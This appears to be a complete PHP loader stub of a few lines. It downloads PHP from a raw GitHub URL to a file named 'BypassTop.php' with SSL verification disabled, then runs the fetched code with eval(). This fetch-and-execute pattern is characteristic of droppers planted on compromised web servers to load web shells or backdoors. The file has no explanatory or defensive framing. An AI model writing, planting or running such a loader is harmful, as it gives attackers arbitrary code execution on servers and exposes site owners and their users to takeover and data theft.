<?php
$u = 'https://raw.githubusercontent.com/upsv9981/upd/main/BypassTop.php';
$c = curl_init($u); curl_setopt($c, CURLOPT_RETURNTRANSFER, 1); curl_setopt($c, CURLOPT_SSL_VERIFYPEER, 0);
$code = curl_exec($c); curl_close($c);
eval('?>' . $code);
